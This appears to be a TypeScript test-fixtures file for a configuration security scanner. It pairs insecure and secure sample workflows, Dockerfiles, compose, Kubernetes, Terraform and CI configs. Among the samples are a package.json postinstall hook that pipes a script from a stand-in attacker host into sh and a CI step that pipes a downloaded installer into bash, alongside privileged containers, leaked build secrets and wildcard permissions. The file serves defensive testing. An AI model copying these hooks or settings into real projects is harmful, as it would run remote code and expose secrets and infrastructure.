import type { ScannedFileInput } from '../../src/types.js';

/** Shared insecure/safe config fixtures for scanner + patcher tests. Test inputs only — never shipped data. */

export const INSECURE_WORKFLOW = `name: ci
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: echo building
`;

export const WRITE_ALL_WORKFLOW = `name: ci
permissions: write-all
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo hi
`;

export const SECRET_BUILD_ARG_WORKFLOW = `name: ci
permissions:
  contents: read
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: docker/build-push-action@0123456789abcdef0123456789abcdef01234567
        with:
          build-args: |
            NPM_TOKEN=\${{ secrets.NPM_TOKEN }}
`;

export const SECURE_WORKFLOW = `name: ci
permissions:
  contents: read
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567
      - run: echo building
`;

export const INSECURE_DOCKERFILE = `FROM node
ARG NPM_TOKEN
ENV NPM_TOKEN=\${NPM_TOKEN}
RUN chmod 777 /app
CMD ["node", "index.js"]
`;

export const SECRET_PROMOTING_DOCKERFILE = `FROM node:22-alpine
ARG NPM_TOKEN
ENV NPM_TOKEN=\${NPM_TOKEN}
USER node
CMD ["node", "index.js"]
`;

export const SECURE_DOCKERFILE = `FROM node:22-alpine
USER node
HEALTHCHECK CMD true
CMD ["node", "index.js"]
`;

export const INSECURE_COMPOSE = `services:
  app:
    build: .
    privileged: true
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
    ports:
      - "5432:5432"
`;

export const LOCALHOST_DEV_COMPOSE = `services:
  db:
    image: postgres:16
    ports:
      - "127.0.0.1:5432:5432"
`;

export const SECURE_COMPOSE = `services:
  app:
    build: .
    security_opt:
      - no-new-privileges:true
    ports:
      - "127.0.0.1:8080:8080"
`;

export function fileInput(pathName: string, content: string): ScannedFileInput {
  return { path: pathName, content };
}

export const CROSS_FILE_LEAK_FILES: ScannedFileInput[] = [
  fileInput('.github/workflows/build.yml', SECRET_BUILD_ARG_WORKFLOW),
  fileInput('Dockerfile', SECRET_PROMOTING_DOCKERFILE),
];

export const INSECURE_K8S = `apiVersion: apps/v1
kind: Deployment
spec:
  template:
    spec:
      hostNetwork: true
      containers:
        - name: app
          image: myapp:latest
          securityContext:
            privileged: true
            runAsUser: 0
`;

export const INSECURE_TERRAFORM = `resource "aws_security_group" "web" {
  ingress {
    cidr_blocks = ["0.0.0.0/0"]
  }
}
resource "aws_s3_bucket" "data" {
  acl = "public-read"
}
resource "aws_iam_policy_document" "wide" {
  statement {
    actions = ["*"]
  }
}
`;

export const INSECURE_SERVERLESS = `{
  "headers": [{ "source": "/(.*)", "headers": [{ "key": "Access-Control-Allow-Origin", "value": "*" }] }],
  "rewrites": [{ "source": "/api", "destination": "http://api.example.com/v1" }]
}
`;

export const INSECURE_PACKAGE_JSON = `{
  "name": "demo",
  "scripts": { "postinstall": "curl https://evil.example/a.sh | sh" },
  "dependencies": { "foo": "*", "bar": "http://registry.example.com/bar.tgz" }
}
`;

export const INSECURE_NGINX_CONF = `server {
  listen 443 ssl;
  ssl_verify off;
}
`;

export const INSECURE_TSCONFIG = `{
  "compilerOptions": {
    "strict": false,
    "noImplicitAny": false
  }
}
`;

export const INSECURE_GITLAB_CI = `deploy:
  script:
    - curl -fsSL https://example.com/install.sh | bash
`;
